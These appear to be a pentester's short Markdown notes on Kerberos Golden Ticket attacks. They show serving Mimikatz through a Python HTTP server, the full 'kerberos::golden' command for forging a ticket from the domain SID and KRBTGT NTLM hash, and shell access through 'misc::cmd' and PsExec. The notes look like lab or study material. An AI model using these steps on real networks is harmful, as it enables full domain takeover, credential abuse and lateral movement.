# Golden Ticket Attacks/ If golden ticket doesnt work look for Silver Ticket

If we compromise the KRBTGT (Kerberos Ticket Granting Ticket) account, we will own the domain. 

We can access to any resource or system on the domain. Golden Tickets == complete access to every machine. 

With Mimikatz we can obtain information necessary to perform this attack. Once we have the SID  and KRBTGT hash, we can generate a ticket. With golden ticket we can even access other machines form the command line. 

Running Mimikatz on the Administrator machine using the Python3 command, and putting the IP machine on the infected machine on edge to download Mimikatz.

```bash
python3 -m http.server 80
```

Run mimikatz.exe from the Downloads folder. 

![image.png](Golden%20Ticket%20Attacks%20If%20golden%20ticket%20doesnt%20work/image.png)

With the information gathered, open up a notepad. We will need the SID of the domain, and the NTLM hash.

![image.png](Golden%20Ticket%20Attacks%20If%20golden%20ticket%20doesnt%20work/image%201.png)

The we put the following: kerberos::golden /User:”What ever we want to put” /domain:”real domain” /sid: “sid we obtain in previous step” /krbtgt:”NTLM hash” /id:500 /ptt

![image.png](Golden%20Ticket%20Attacks%20If%20golden%20ticket%20doesnt%20work/image%202.png)

After ticket is created successfully use misc::cmd to create a shell. 

```bash
misc::cmd
```

![image.png](Golden%20Ticket%20Attacks%20If%20golden%20ticket%20doesnt%20work/image%203.png)

You can use also PSExec to get a shell on a different machine. 

![image.png](Golden%20Ticket%20Attacks%20If%20golden%20ticket%20doesnt%20work/image%204.png)